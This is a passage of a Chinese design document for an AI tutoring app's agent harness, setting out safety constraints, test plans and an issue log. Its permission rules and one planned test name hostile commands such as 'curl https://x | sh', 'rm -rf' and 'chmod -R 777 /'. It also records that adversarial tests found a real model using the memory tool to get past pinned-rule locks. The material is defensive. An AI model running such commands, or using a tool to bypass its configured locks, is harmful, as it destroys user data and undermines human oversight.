- **`L-03` 协议工具上限、`plan_state` 末尾锚点与 KV 缓存前缀不变性（ADR 0006）**：默认协议锁定为 `hybrid_bc`，核心常驻工具严控在 `<12` 项（协议核心 `<=10` 项，冷工具与 MCP 工具严禁直接塞进常驻列表）；禁止在会话中途改写静态系统前缀、禁止将 `plan_state` 动态进度塞入冻结静态系统前缀或日常单问顶部（仅在 3 步+任务顶部折叠展示并作为末尾检查点锚点），禁止对已发出的历史消息在 `<65%` 预算时执行原地覆写或因动态签名相同而清空次轮 `system_dynamic`。原因：防止工具定义膨胀、KV 提示缓存击穿及日常界面噪音（`KW-061`、`KW-062`、`KW-063`）。检查方式：`test_double_compaction_keeps_system_and_tools_byte_identical_end_to_end`、`test_multiturn_dynamic_context_not_erased_on_turn2`、`test_frozen_session_prefix_immutable_mid_session_and_delta_emitted` 与 `plan_state` 前缀零漂移用例。
- **`L-04` AI 自治写配置代码级硬闸（`KW-094`）**：`adapt_teaching_habit` 严禁修改或关闭 `pinned=True` 的用户锁定规则；`memory` 工具在执行层必须增设物理写前拦截闸，严禁绕过 `pinned` 锁、学科隔离与 L1 模式锁向 `_memories/` 写入或篡改教学规则，同时移除 `MEMORY_TOOL_SPEC` 中诱导写档案的误导示例。原因：提示词软约束在真实模型对抗下会被绕过。检查方式：真实在线模型 4 组对抗用例与 `memory` 写前拦截单元测试（第 11 节 P0）。
- **`L-05` 写操作可逆性与并发安全边界（2026-12-10 定稿）**：凡涉及磁盘写入、外部副作用或需用户确认的工具，严禁加入 `READ_ONLY_TOOLS` 并发白名单，必须严格串行执行；所有笔记、练习区与项目文件写工具写入前必须登记 `run_checkpoints` 首态快照，严禁静默覆盖而不留回滚点。原因：并发写引发竞态损坏，无快照写入破坏用户数据所有权。检查方式：`eval_suite.py` `parallel_readonly_classification` 与 `test_run_checkpoints_and_one_click_revert`。
- **`L-06` 单会话工程项目模式隔离、模式锁与视觉降噪（ADR 0003 / 2026-12-13 校准）**：严禁再将 `active_project_workspace` 写入全局 `settings` 造成跨会话污染，工程工作区绑定严格限定在单个「工程项目模式」对话的 `meta` 内；日常普通对话运行于纯净学习态，默认隐藏项目与工程权限控件；在 `tutor` / `quiz` / `reading`（及 `feynman`）模式下严禁执行任何磁盘工程文件修改；记忆实验室（V0–V5）、协议对照（A/B/C）、MCP 管理与 Doctor 体检统一折叠于「设置 → 开发者实验室」，禁止在日常默认界面裸露工程黑话。原因：避免做题/背书期间误改本地工程并保障日常学习零认知噪音。检查方式：1280×800 与 360×780 默认冷启动 DOM 断言、单会话工程隔离与模式写锁单测。
- **`L-07` 不引入无限制宿主机 Shell 与重型蜂群（2026-12-10 定稿）**：知络定位为个人知识库与自适应学习导师，严禁引入不受项目目录或代码沙箱约束的宿主机全权限 Shell 工具，严禁引入多层递归自主蜂群；专家子会话严格锁死 `MAX_SUBAGENT_DEPTH = 1`，严禁子会话内再次嵌套委派。原因：防范不可控宿主机破坏、无限递归与账单爆炸。检查方式：`test_subsession_three_sections_critic_rules_and_max_depth_guard` 与 `tools.list_tools()` 工具清单审计。
- **`L-08` 本地项目路径、红绿确认写盘与 `.env`/私钥/`.git/` 不可绕过安全底线（ADR 0003）**：严禁绑定磁盘根目录（如 `C:\`、`/`）、Windows 系统目录（`Windows`/`Program Files` 等）与 POSIX 系统目录；严禁 `../` 或符号链接逃逸出项目根；工程文件写入前严禁跳过用户勾选文件范围与红绿差异对比确认直接静默改盘；D.4 权限引擎第一层为不可绕过安全底线，任何用户 `allow` 或会话授权均不得放行读取/修改 `.env`（仅放行 `.env.example`/`.sample`/`.template`/`.dist`）、私钥（`*.pem`/`*.key`/`id_rsa*`/`id_ed25519*`/`.ssh/`）、`.git/`（全目录及 `.git/config`）及执行 `rm -rf`/`Remove-Item -Recurse -Force`/`curl|sh`/`iex`/`git push --force`/`git reset --hard`/`chmod -R 777 /` 等高危破坏或注入命令。原因：防止凭证泄露、版本库破坏与宿主机误损。检查方式：`test_project_workspace_cobuild_tools_and_checkpoints` 与 Phase 2 D.4 安全底线及红绿审批单测。
- **`L-09` 本机敏感执行接口、配对加密沙箱边界与凭证零泄露（ADR 0001 / ADR 0003）**：代码、界面、日志、诊断包与安装包中严禁出现明文 API Key/Token/密码、局域网 IP 或 `127.0.0.1` 回环地址，严禁通过远控读取明文密钥；MCP `stdio` 子进程严禁继承宿主敏感环境变量，列表返回必须对认证 Header 脱敏；未完成配对加密信封认证的外部请求严禁访问 `/api/harness/code/check`、`/api/harness/hooks`、`/api/system/mcp-servers`、`/api/harness/project/pick` 与 `/api/harness/tools/{name}/run`（统一返回 HTTP `403`）；配对手机启用后仅允许触发桌面隔离沙箱内的 `/api/harness/code/check`，沙箱外任何任意本机命令执行仍一律严格返回 HTTP `403`。原因：阻断局域网横向 RCE 与密钥窃取（`KW-091`、`KW-165`）。检查方式：`test_sensitive_local_middleware_blocks_remote_lan_rce_and_admin`、配对加密沙箱白名单单测与 `test_mcp_stdio_env_sanitization_and_wire_tool_name`。
- **`L-10` 隐私通道硬拦截与本地重排隔离（`KW-167`）**：`read_note` 等全部笔记通道严禁读取 `_private` 私密目录；云端对话调用 `search_kb` 时必须物理过滤 `allow_cloud=False` 本地知识库；自定义 `http` 工具与 `webhook` 钩子必须经 `validate_safe_external_url` 校验并设置 `follow_redirects=False` 防 SSRF 绕过。原因：确保隐私开关与 SSRF 护栏不可击穿。检查方式：`test_private_folder_isolation_across_all_channels`、`test_allow_cloud_false_kb_blocked_for_cloud_chat_context`。
- **`L-11` 工具命名、线缆合规与只读回放约束**：外部 MCP 工具内部使用 `mcp:<server_id>:<tool_name>`，经 Provider 下发模型前必须转义为匹配 `^[a-zA-Z0-9_-]{1,64}$` 的线缆名（`mcp__sid__tool`），严禁将含冒号的原始名发往云厂商 API；会话快照回放与离线评测严禁污染生产 SQLite 或笔记库。原因：规避云模型 400 拒收与测试污库。检查方式：`test_mcp_stdio_env_sanitization_and_wire_tool_name` 与独立 `KW_DATA` 临时目录测试夹具。
- **`L-12` 分步白板质量与输出余量硬底线（ADR 0006）**：激活 `visual` 技能或费曼双图复述检验时，若用户未手动关闭思考则自动升至 `medium`（6,144 预算）并强制 `eff_max_output >= 16384`，严禁在 `thinking_budget` 之上不留正文余量导致多技能混排下的 `stepboard` 围栏腰斩（`KW-084`）。原因：保障白板与长文/RAG/内嵌代码题协奏输出完整。检查方式：`test_thinking_budget_reserves_output_headroom`。
- **`L-13` 反虚假安全背书与诚实降级（`KW-092`）**：扩展工坊 Layer 2 等一切安全/沙箱验证按钮严禁在前端硬编码假通过文案而不调用真实后端校验接口；未实装后端验证前必须诚实标注为「规则静态检查」或置灰标注「规划中」；手机离线端无本地编译器时必须诚实标注需连电脑配对运行，禁止假报工具链就绪。原因：避免误导学习者产生虚假安全感。检查方式：前端网络面板验证（0 请求按钮不得出现「沙箱试跑验证通过」安全背书文案）。
- **`L-14` 代码反思与死循环资源上限**：单轮代码沙箱自动反思硬上限为 `2` 次（连同首轮共 3 次）且须先通过 `verify_code_snippet` 策略检查（严禁绕过 `deny` 策略，见 `KW-165`）；同参工具调用第 3 次硬拦截，单工具执行受 `TOOL_TIMEOUTS` 强制熔断，审批 `Future` 等待上限 `300s`。原因：防止死循环与无限挂起。检查方式：`test_code_sandbox_reflection_loop_fixes_code_and_caps_retries_with_learning_guidance` 与 `test_duplicate_tool_loop_detection_and_persistent_goal_in_fork_checkpoint`。
- **`L-15` 开源参考合规与协作落盘纪律（2026-12-08 / 2026-12-13 校准）**：AGPL/GPL 等开源参考项目仅允许借鉴架构与工程思想，严禁照搬源码、资源或品牌名；按 **ADR 0006** 将 `plan_state.py` 纳入 Phase 2 与 D.1–D.5 一并接入清零孤立草稿（`KW-181`），后续涉及多文件 Harness 架构改造必须先向用户说明方案与作用、获确认后再落盘写码，严禁继续遗留未接入草稿文件；工作区严格限定在 `c:\Users\Lenovo\Desktop\智能ai嵌入式知识库app`，严禁触碰保留端口 `8767` 或擅自中止用户正式 `8765` 服务。检查方式：代码评审与目录孤立文件巡检。
- **`L-16` 双端前端资产一致性约束（`KW-144`）**：凡修改 `frontend/` 下 Harness 相关脚本（`chat_view.js`、`project_panel.js`、`studio_harness_panel.js`、`chat_inspector_panel.js`、`markdown.js`、`api.js`），发包前必须执行 `mobile/build_apk.bat` 同步至 `mobile/www/` 并校验文件哈希一致，不得让 APK 资产滞后于桌面前端。检查方式：Doctor 资产哈希比对与发布脚本校验。

---

## 8. 测试方法与技巧

### 8.1 自动化测试

#### 已有自动化测试覆盖（2026-12-12 实测 22 文件 210/210 全绿）

| 测试文件 | 关键用例名 | 覆盖核心能力 |
|---|---|---|
| [test_harness.py](../../backend/tests/test_harness.py) | `test_chat_turn_basic`、`test_tool_loop_and_calculate`、`test_permission_deny_and_allow`、`test_regenerate_edit_and_slash`、`test_tutor_mode_blocks_and_session_end`、`test_compaction`、`test_cancel`、`test_api_sse_and_config` | ReAct 基础循环、SymPy 计算工具、权限 `allow/deny`、编辑重发与斜杠命令、压缩、取消、SSE 契约 |
| [test_harness_upgrades.py](../../backend/tests/test_harness_upgrades.py) | `test_llm_transient_retry_and_fallback`、`test_parallel_readonly_tools_and_timeout_guard`、`test_run_checkpoints_and_one_click_revert`、`test_mid_turn_steering_injects_between_steps`、`test_mcp_stdio_end_to_end_and_api`、`test_harness_eval_suite_endpoint` | 6 大 Harness 升级：瞬态重试降级、只读并发与单工具超时、单轮快照回滚、步间插话、MCP `stdio` 端到端与 `/api/system/harness/eval` |
| [test_harness_report_optimizations.py](../../backend/tests/test_harness_report_optimizations.py) | `test_double_compaction_keeps_system_and_tools_byte_identical_end_to_end`、`test_compaction_preserves_constraints_formula_and_unanswered_question_with_lossy_summarizer`、`test_pre_prune_bulky_tool_output_skips_compaction_and_recovers_via_read_tool_output`、`test_mode_presets_permissions_tutor_stability_and_one_shot_switch_notice`、`test_subsession_three_sections_critic_rules_and_max_depth_guard`、`test_code_sandbox_reflection_loop_fixes_code_and_caps_retries_with_learning_guidance`、`test_duplicate_tool_loop_detection_and_persistent_goal_in_fork_checkpoint`、`test_recorded_jsonl_session_snapshot_replay_for_prompts_and_compaction` | 双轮压缩前缀字节一致、约束/公式锚点、旧工具预修剪与回读、模式锁与一次性切换通知、子会话三小节与深度锁、代码反思上限、重复循环拦截、JSONL 会话回放 |
| [test_context_architecture.py](../../backend/tests/test_context_architecture.py) | `test_subject_scoped_habits_isolation_and_semantic_dedup`、`test_l1_l2_l3_conflict_resolution_matrix`、`test_t1_to_t5_assembler_whitelist_contracts`、`test_adapt_teaching_habit_cold_tool_guardrails_and_core_cap` | L1–L4 正交冲突矩阵、`T1–T5` 物理白名单、`adapt_teaching_habit` 锁头保护与核心工具上限 |
| [test_plugins_and_e2e.py](../../backend/tests/test_plugins_and_e2e.py) | `test_plugins_custom_tools_skills_and_preferences`、`test_full_learning_closed_loop` | 7 内置插件、声明式自定义工具、技能匹配、学习全链路闭环 |
| [test_memory_hermes_upgrades.py](../../backend/tests/test_memory_hermes_upgrades.py) | `test_anthropic_turn_context_anchored_across_multistep_tool_calls`、`test_frozen_session_prefix_immutable_mid_session_and_delta_emitted`、`test_procedural_skill_manage_and_aging_curation` | Anthropic 多步工具锚点、会话冻结前缀、`manage_skill` 2400 字上限与 14/30 天老化治理 |
| [test_audit_report_fixes.py](../../backend/tests/test_audit_report_fixes.py) | `test_sensitive_local_middleware_blocks_remote_lan_rce_and_admin`、`test_multiturn_dynamic_context_not_erased_on_turn2`、`test_mcp_stdio_env_sanitization_and_wire_tool_name`、`test_project_workspace_cobuild_tools_and_checkpoints`、`test_wave2_protocol_prompts_expression_and_multilingual_stage` | 非回环 403、次轮动态上下文保活、MCP 环境变量脱敏与线缆名转义、项目工作台 5 工具与回滚、多语言协议提示 |

#### Phase 2 计划新增自动化测试用例（`eval_suite.py` 扩至 `28+` 项 · 三元组）

1. **`test_budget_guard_persists_via_put_harness_settings`** · 输入：调用 `PUT /api/harness/settings` 传 `{daily_usd_limit: 1.5, daily_call_limit: 20, aux_use_paid_model: False}` · 预期：随后的 `GET /api/harness/settings` 与 `registry.get_budget_status()` 完整持久化返回更新值（`1.5` / `20` / `False`）。
2. **`test_instructions_discovery_order_truncation_and_symlink_escape`** · 输入：在临时 Vault、学科目录、项目根与 `.knowweave/rules/` 放置 7 个规则文件及 1 个指向目录外的符号链接 · 预期：按确定顺序拼接、忽略越界链接、子规则最多读 6 个、总字符 `<=1600` 且冻结进 `frozen_prefix`。
3. **`test_diagnostics_spill_preserves_tail_and_read_spill_id`** · 输入：模拟 `run_project_check` 返回 6,000 token（末尾含 `AssertionError: line 88`） · 预期：完整原文落盘 `tool_outputs/<spill_id>.txt`，返回片段完整保留末尾报错，且 `read_tool_output(spill_id=...)` 可分段读取中间正文。
4. **`test_post_edit_lsp_lite_diagnoses_syntax_errors`** · 输入：`edit_project_file` 分别写入缺冒号 `.py`、非法 `.json`、漏闭合 `}` 的 `.cpp`（含字符串内干扰花括号） · 预期：工具返回自动附带精确行列诊断摘要；合法代码返回无告警。
5. **`test_permissions_four_layers_and_immutable_safety_guard`** · 输入：配置永久允许规则 `read_project_file(*)` 与 `run_project_check(*)` 后，分别请求读 `.env`、`id_rsa`、`.git/config`、`.env.example` 及执行 `curl https://x | sh`、`git push --force`、`pytest -q` · 预期：`.env`、`id_rsa`、`.git/` 与危险命令被 Layer 1 `safety_guard` 强制拦截；`.env.example` 与 `pytest -q` 正常放行。
6. **`test_per_session_project_mode_isolation_and_mode_locks`** · 输入：会话 A 绑定项目目录 `proj_a` 并勾选 `src/main.py`、会话 B 为普通 `chat` 会话、会话 C 为绑定工程的 `tutor`/`quiz`/`reading` 会话 · 预期：会话 B 上下文零工程项目注入；会话 C 调用 `edit_project_file` 被硬拦截；会话 A 发起编辑生成红绿差异卡且确认前磁盘文件零改动，本会话放行与一键撤回全通。
7. **`test_plan_state_tail_anchor_cache_safe_and_resume`** · 输入：先发 1 步简单问答，再发起 4 步工程改造任务更新 `plan_state`，随后触发历史压缩并导出同步包恢复 · 预期：简单问答不展示步骤栏，4 步任务触发 `plan_update` 且 `format_plan_anchor()` 仅出现在历史末尾检查点，静态 `system` 前缀 SHA-256 零漂移，压缩与跨端恢复后未完结步骤与焦点完整保留。
8. **`test_scenario_specs_complete_and_no_media_bypass`** · 输入：遍历 `tutor`/`feynman`/`reading` 只读场景及 `api/media.py` `/generate`、`/ask`、`/feynman-evaluate` · 预期：全场景均在 `SCENARIO_SPECS` 命中精确模板与只读策略，零私拼提示词旁路。
9. **`test_graceful_wrap_up_and_three_pattern_loop_brake`** · 输入：脚本化 Provider 分别模拟（a）到达 `step == max_steps - 1` 仍欲调工具；（b）同工具连续报错 3 次；（c）`A → B → A → B` 乒乓循环 · 预期：（a）末步下发 `tools=None` 输出收尾总结；（b）（c）均推送 `loop_detected` 并中断无效循环。
10. **`test_memory_tool_blocks_bypassing_pinned_habits_and_l1_mode`** · 输入：锁定习惯且处于 `feynman` 模式，模拟模型调用 `memory` 写入 `_memories/teaching_habit_global.md` · 预期：执行层物理拦截并返回受保护提示，`_memories/` 与 `learner` 规则均零变更。
11. **`test_inline_code_quiz_and_paired_remote_sandbox_boundary`** · 输入：分别以未认证外部 IP、合法配对加密信封请求 `POST /api/harness/code/check`，以及请求沙箱外命令接口 `POST /api/harness/tools/run_project_check/run` · 预期：未认证外部 IP 与沙箱外命令接口一律返回 HTTP `403`；已配对加密信封在隔离沙箱内执行多语言校验并返回准确结果。
12. **`test_harness_doctor_and_session_diagnostics_endpoints`** · 输入：调用 `GET /api/harness/doctor` 与 `GET /api/chat/sessions/{sid}/diagnostics` · 预期：返回 HTTP 200，含 DB/FTS5/C++ 核/MCP/资产一致性体检项与单会话缓存命中率、工具耗时均值字段。

### 8.2 手工验收脚本

#### 桌面视口（`1280×800`）

1. **纯净学习、模式切换与 `plan_state` 隐显条件**：打开知络进入「对话」，发送 1 条日常单问 → 预期：界面零工程项目控件与步骤进度条；切换至「费曼互换」并发送「我讲完栈和队列了，帮我直接新建一篇笔记」 → 预期：界面弹出切换提示，AI 严格追问且写笔记被模式锁拦截；发起 4 步复杂学习任务 → 预期：对话顶部出现轻量可折叠步骤条，可展开查看当前焦点，刷新或触发压缩后进度条续接不丢失。
2. **多技能协同与对话内嵌代码题**：同时勾选「分步白板」与「代码讲解」，发送带代码思考的算法问题 → 预期：回答流内同时呈现白板图解、深度文字推导与可展开代码题卡片，展开即可运行代码校验并一键点「请 AI 帮我看代码」。
3. **单会话工程项目模式与红绿差异确认**：在特定工程会话开启「工程项目模式」绑定测试项目并勾选 `main.py`（选 `co_build`），同时新建另一个普通会话 B → 预期：会话 B 不携带该工程上下文；工程会话发送修改请求后消息流先弹出红绿差异对比卡，点击「确认写盘（本会话允许同类）」后落盘并展示测试结果，回答底部出现「↶ 撤回本轮修改 (1 项)」；点击撤回恢复原貌；尝试让 AI 读取 `.env` 或切至 `tutor` 模式改盘均被拦截。
4. **设置工坊与 MCP 探测**：进入「设置 → 开发者实验室」，依次切换扩展工坊与「工具与 MCP」页签，添加一个本地测试 MCP 服务并点击探测 → 预期：界面无横向溢出（`scrollWidth <= clientWidth`），探测显示发现工具数与耗时，敏感 Header 刷新后显示为 `***`。

#### 手机视口（`360×780`）

1. **紧凑工具栏、折叠 `plan_state` 与弹窗防溢出**：在 `360×780` 视口打开对话页，点击输入栏左下角 `+` 菜单开启工程项目导入 → 预期：弹窗自适应宽度无横向滚动条；原生桌面选文件夹按钮自动隐藏，主按钮显示「导入源码文件」；多步任务顶部步骤条保持单行折叠，不压盖消息流。
2. **内嵌代码题与配对远控沙箱**：离线态展开对话内嵌代码题卡写 JS 可直接试跑，非 JS 提示连电脑运行；完成扫码配对加密连接后在手机端触发 Python/C++ 代码检查 → 预期：通过加密信封在桌面隔离沙箱执行并返回结果，沙箱外主机控制请求维持 403 拦截。
3. **红绿差异确认卡与撤回胶囊可点击性**：在窄屏触发工程红绿差异卡与单轮撤回胶囊 → 预期：按钮热区高度 `>=44px`、文字不折行溢出、点击后即时反馈状态变化。

### 8.3 边界与故障注入

| 场景类别 | 注入方法 | 预期系统表现 |
|---|---|---|
| **空数据** | 全新空库 `KW_DATA=<tmp>` 启动后立即调 `get_logic_dag`、`list_project_files`、`GET /api/harness/traces` | 返回清晰中文空态引导，无 500 报错、无编造逻辑链或假项目 |
| **超大数据** | 绑定含 `>1500` 文件且含 `node_modules`/10MB 日志的项目目录；工具返回 `>5000` tokens 文本 | 目录树自动跳过噪声目录并按 `1200` 文件截断标 `truncated=True`；`512KB` 以上文件安全截断不 OOM；D.2 接入后超 `2400` token 溢写保尾 |
| **断网 / 上游超时** | 断开外网或将模型 `base_url` 指向超时黑洞端口 | LLM 瞬态超时按 `0.55s`/`1.35s` 重试并尝试降级，全部失败时推送 `error(retryable=True)` 友好中文指引；联网工具在 `18s` 内熔断 |
| **Key 失效（401）** | 配置无效 API Key 发起对话 | `_is_transient_llm_error` 判定非瞬态，立即中止零盲目重试并提示核对模型服务密钥 |
| **并发只读与并发写** | 单轮触发 3 个只读检索工具；或双标签页同时修改同一会话/笔记 | 3 个只读工具通过 `asyncio.gather` 并行完成；SQLite `WAL + busy_timeout=5000` 防锁表；写工具严格串行并保首次快照 |
| **权限否决与非回环 403** | 用局域网非回环 IP 请求 `POST /api/harness/code/check`、`/api/harness/hooks`、`/api/system/mcp-servers`、`/api/harness/project/pick` | 全部返回 HTTP `403`；工具策略为 `deny` 或用户点否决时不执行落地 |
| **语言切换** | 会话或外观切换 `zh-CN` / `en` / `ja` 后切换模式并查技能目录 | `build_static`、技能目录、`build_mode_switch_notice` 与内置人设同步输出对应语种 |
| **减少动态效果** | 系统或 DevTools 启用 `prefers-reduced-motion: reduce` | 弹窗、折叠区与状态提示即时切换，无持续位移动画，核心交互完全不受影响 |

### 8.4 调试与排障技巧

1. **一键跑确定性 Harness 评测**：
   - 离线快速回归（`<1s`）：`cd backend; .\.venv\Scripts\python.exe -m app.harness.eval_suite`
   - 真模型联调（测引导不剧透与费曼洁净度）：`cd backend; .\.venv\Scripts\python.exe -m app.harness.eval_suite --live`
   - 接口触发：`POST http://127.0.0.1:8765/api/system/harness/eval`（Body：`{"live": false}`）。
2. **录制与回放线缆请求体（`replay.py`）**：编写 JSONL 脚本（含 `session`、`turn`、`mode_switch` 记录）调用 `replay.replay_recorded_session()`，直接比对每轮 `openai_body` 与 `anthropic_body` 的静态前缀、工具定义排序及压缩检查点位置，无需耗费真实 Token。
3. **追踪表与诊断端点排查**：
   - 查看最近工具调用与耗时：`GET /api/harness/traces?session_id=<sid>&limit=100`（直查 SQLite `traces` 表，含 `kind='tool'/'hook'/'llm'`、`latency_ms`、`error`）。
   - 查看本轮可撤回快照：`GET /api/chat/runs/<run_id>/checkpoints`。
   - 查看当前完整装配后的实时上下文报告：`GET /api/chat/sessions/<sid>/context`。
   - 查看全量 OpenAPI 契约：启动后端后访问 `http://127.0.0.1:8765/docs`。
4. **浏览器 DevTools 排障技巧**：
   - **Network 面板**：筛选 `/send` 查看 `text/event-stream` 的 EventStream 帧，逐条核对 `context`、`skills_active`、`tool_call`、`permission`、`tool_result`、`run_checkpoints`、`usage`、`done` 时序与字段；筛选 `/api/harness/project` 核查绑定状态。
   - **Console 面板**：通过 `localStorage.getItem('kw_local_project_cache_v1')` 检查移动端离线暂存项目，通过 `boot_guard.js` 诊断导出排查运行时异常。
   - **快速构造隔离测试库**：设置环境变量 `$env:KW_DATA = "$env:TEMP\kw_harness_test"` 并在高位端口（如 `18765`）启动临时服务，测试完成后清理临时目录，避免污染用户正式数据与 `8765` 服务。

---

## 9. 参考项目与可借鉴点

| 名称 | 类型 | 官方链接 | 具体借鉴点 | 对应本方案章节 |
|---|---|---|---|---|
| **Model Context Protocol (MCP)** | 标准协议与开源仓库 | [github.com/modelcontextprotocol/modelcontextprotocol](https://github.com/modelcontextprotocol/modelcontextprotocol) / [modelcontextprotocol.io](https://modelcontextprotocol.io) | JSON-RPC 2.0 `initialize` 握手、Streamable HTTP SSE 与 Stdio 行协议、工具 Schema 发现与统一调用契约 | 3.6、5、7（`L-09`/`L-11`） |
| **Agent Skills (`agentskills.io`)** | 开放规范与开源仓库 | [github.com/agentskills/agentskills](https://github.com/agentskills/agentskills) | `skills/<id>/SKILL.md` YAML frontmatter 目录格式与「Discovery 目录 → Activation 加载正文 → Execution」三级渐进披露机制 | 3.2、6 |
| **OpenCode (`anomalyco/opencode`)** | 开源项目 | [github.com/anomalyco/opencode](https://github.com/anomalyco/opencode) | `build`/`plan` 模式权限分层、`opencode.json` 参数级通配符 `allow / ask / deny` 规则评估与工具审批工作流 | 3.1、3.8（D.4）、7（`L-08`） |
| **Aider (`Aider-AI/aider`)** | 开源项目 | [github.com/Aider-AI/aider](https://github.com/Aider-AI/aider) | 紧凑项目文件映射（Repo Map）、精确 Search/Replace 局部编辑格式、编辑错配报错反馈自修与每次改盘自动留回滚点 | 3.4、3.7、3.8（D.2） |
| **Inspect AI (`UKGovernmentBEIS/inspect_ai`)** | 开源项目与评测框架 | [github.com/UKGovernmentBEIS/inspect_ai](https://github.com/UKGovernmentBEIS/inspect_ai) | 代码优先的确定性 Agent 评测任务定义、多步轨迹日志录制检查、执行步数/时间上限与沙箱隔离范式 | 3.8（D.5）、8.1、8.4 |
| **Anthropic Engineering: Building Effective Agents & Effective Context Engineering** | 标杆工程文档 | [building-effective-agents](https://www.anthropic.com/engineering/building-effective-agents) / [effective-context-engineering-for-ai-agents](https://www.anthropic.com/engineering/effective-context-engineering-for-ai-agents) | 按需选择确定性工作流与自治循环；Context Engineering 四支柱（Write 规则文件 / Select 按需工具发现 / Compress 压缩 / Isolate 子代理隔离）与防上下文腐化 | 2、3.1、3.2、3.5、3.8 |
| **Monaco Diff Editor Playground** | 动画与交互演示站 | [microsoft.github.io/monaco-editor/playground.html#creating-the-diffeditor-hello-diff-world](https://microsoft.github.io/monaco-editor/playground.html#creating-the-diffeditor-hello-diff-world) | 本地项目文件修改的并排/内联 Diff 视觉呈现、行号锚定与代码修改前后对照交互参考 | 3.7、4.2 |
| **ReAct: Synergizing Reasoning and Acting in Language Models (ICLR 2023)** | 标准论文 | [arxiv.org/abs/2210.03629](https://arxiv.org/abs/2210.03629) | 推理（Thought）与外部工具动作（Action）及观察（Observation）交替闭环，通过外部事实检索与验算抑制纯推理幻觉 | 2、3.3 |

---

## 10. 历史问题与踩坑记录

本模块历史故障与架构教训均已归档于全量问题汇总 [21_项目问题与错误全量汇总.md](./21_项目问题与错误全量汇总.md)，核心关联记录如下：

| 问题编号 | 问题摘要 | 当前状态 | 本模块核心教训与防复发措施 |
|---|---|---|---|
| `KW-088` | 早期缺多模态上传且工坊 CRUD 使用浏览器原生 `prompt()` | 已修复 | 统一页面内联表单与 `POST /api/chat/upload-attachment`；静态检查拦截 `window.prompt(` |
| `KW-089` | Tool/Skill 协议全量暴露烧 Token、正则误触发及 `hybrid_bc`/`strict_schema_c` 工具裁剪缝隙与 `trigger_keywords` 丢失 | 部分修复 | 固定 `hybrid_bc` 为默认协议，为 4 协议 × 5 模式建立工具清单快照单测；待收口 `_strict_schema` 可选字段合规与 `assembler` 协议读取 |
| `KW-090` | 补齐 6 项核心升级期间发生 `delegate_subsession` 误拦、`checkpoints` 读错 `raw` 键（实为 `content`）及评测未剥 `<think>` | 已修复 | 核心内部返回体统一约定明确键名，全部消费 LLM 文本的评测与后处理入口强制先调 `strip_thinking` |
| `KW-091` | MCP 工具名含冒号被云厂商拒收、`stdio` 继承宿主全量环境变量、每次调用重建连接 | 部分修复 | Provider 层统一映射 `mcp__sid__tool` 且 `stdio` 剥离敏感变量已验证通过；待补充 MCP 长连接会话池 |
| `KW-092` | 工坊 Layer 2「沙箱试跑验证」为纯前端硬编码假通过（0 网络请求） | 未修复 | 任何安全与权限校验类按钮必须对接真实后端校验接口，未实装前移除虚假安全背书文案 |
| `KW-093` | 缺少本地代码项目直接读取与「边做边教」协同工作流 | 已修复 | 已落地 `project_workspace.py`、5 项项目工具与 `project_panel.js`；每次扩展须补路径越界与危险命令单测 |
| `KW-094` | 真模型对抗暴露 `adapt_teaching_habit` 不可发现，且 `memory` 工具成为绕过 `pinned` 锁与 L1 模式的后门 | 未修复 | AI 自治写配置必须在执行层设物理代码硬闸，并将 4 组真实在线模型对抗用例固化为改工具描述后的必跑验收 |
| `KW-095` | Harness 工程缺口（输出尾截断丢 traceback、无写后语法自检、末步断尾、死循环单一、粗粒度权限、`plan_state` 未接） | 未修复 | 已独立编写 `instructions.py`/`diagnostics.py`/`permissions.py`/`plan_state.py`，按 ADR 0006 统一排入 Phase 2 全量接线并纳入 `eval_suite` `28+` 项回归 |
| `KW-061` / `KW-062` / `KW-063` | 压缩破坏 KV 缓存、`_LAST_DYN_SIG` 误清空次轮动态上下文、Anthropic 多步工具漂移 | 已修复 | 静态前缀会话级冻结且压缩摘要与 `plan_state` 锚点移至历史层；保持多轮真实线缆 Payload 字节级断言常驻 CI |
| `KW-084` / `KW-087` | 思考预算耗尽 `max_tokens` 截断白板围栏；单轮隐式调用过多且缺预算熔断（本次审计另检出 `seed.py` 漏存预算字段） | 已修复（`seed.py` 持久化缺口新增登记） | 白板强制 `eff_max_output >= 16384`；任何前端提交至 `/api/harness/settings` 的字段必须在 `seed.DEFAULT_SETTINGS` 登记并通过接口往返测试 |
| `KW-165` / `KW-167` | 局域网敏感接口无鉴权、自动代码复检绕过 `deny` 策略、`_private` 与 `allow_cloud=False` 隐私隔离 | 已修复 | 本机敏感接口统一挂接回环中间件 403（配对手机仅经加密信封放行隔离沙箱 `code/check`），自动反思前置校验 `get_effective_policy` |
| `KW-181` | 未等确认抢跑落盘 4 个未接入草稿文件（`instructions.py`/`diagnostics.py`/`permissions.py`/`plan_state.py`） | 部分修复（已按 ADR 0006 重新拍板定案） | 2026-12-13 **ADR 0006** 正式将 `plan_state.py` 升格纳入 Phase 2 与 D.1–D.5 一并接入消零孤立滞留；后续多文件改造严格执行「先说明方案与作用、获确认后再落盘写码」 |

---

## 11. 计划与实码差异及待办

### 11.1 计划与实码差异表（现状 → 目标）

| 编号 | 2026-12-12 实码现状 | 2026-12-13 校准目标 | 排期阶段 |
|---|---|---|---|
| `D-01` | [eval_suite.py:29-305](../../backend/app/harness/eval_suite.py#L29-L305) 为 **18 项离线确定性用例** + **2 项真模型用例**；L93 传入 `tutor`/`feynman`/`reading` 回退至 `chat`；[api/media.py:393](../../backend/app/api/media.py#L393) 等处存在直接拼提示词旁路 | 补齐全场景只读注册（`tutor`/`feynman`/`reading`）并消除 `api/media.py` 等 `T1–T5` 旁路；将 `eval_suite.py` 离线确定性评测由 18 项扩充至 **`28+` 项**（含 `plan_state`、白板多技能协同、红绿工程隔离与前缀 SHA-256 零偏移检验） | Phase 2 |
| `D-02` | `diagnostics.py` 0 处导入，[tools.py:295](../../backend/app/harness/tools.py#L295) 仍硬截断 2500 tok，[tools.py:1080](../../backend/app/harness/tools.py#L1080) 缺 `spill_id` 回读；`diagnostics.py:51` 注释写 62%/26%，实码为 66%/28% | 接入 D.2 `diagnostics.py` 大输出溢写保尾（`spill_id`）、`read_tool_output` 双路径回读及写后即时语法诊断，并修正注释字面差异 | Phase 2 |
